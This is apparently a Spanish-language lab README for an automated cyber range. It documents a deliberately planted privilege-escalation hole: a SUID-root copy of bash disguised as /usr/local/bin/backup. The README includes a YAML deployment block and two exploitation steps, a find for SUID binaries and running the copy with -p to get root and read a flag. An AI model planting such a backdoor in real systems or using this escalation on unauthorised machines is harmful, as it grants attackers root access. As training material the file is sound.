# Vulnerabilidad 02 (Linux) — Binario SUID root

**Nodo:** linux-target (CentOS 7)  ·  **Tipo:** Privilege Escalation

## Qué es
Hay una copia de `bash` en `/usr/local/bin/backup` con el **bit SUID** activado y dueño root.
Cualquier usuario sin privilegios que lo ejecute obtiene un shell con permisos de root.

## Bloque para el `cyber_range.yml` (dentro del nodo linux-target)
```yaml
- copy_content:
  - src: /home/TU_USUARIO/Automated-Cyberrange-Cyris/vulns/linux/02_suid_bash/setup.sh
    dst: /root
- execute_program:
  - program: /root/setup.sh
    interpreter: bash
```

## Cómo explotarla (pentest)
1. Ya con un usuario cualquiera en la máquina, buscar binarios SUID:
   ```bash
   find / -perm -4000 -type f 2>/dev/null
   ```
2. Aparece `/usr/local/bin/backup`. Ejecutarlo con `-p` (bash no suelta privilegios):
   ```bash
   /usr/local/bin/backup -p
   id        # euid=0(root)
   ```

## Evidencia / flag
Ya como root, leer una flag protegida (ej. `/root/flag.txt`).
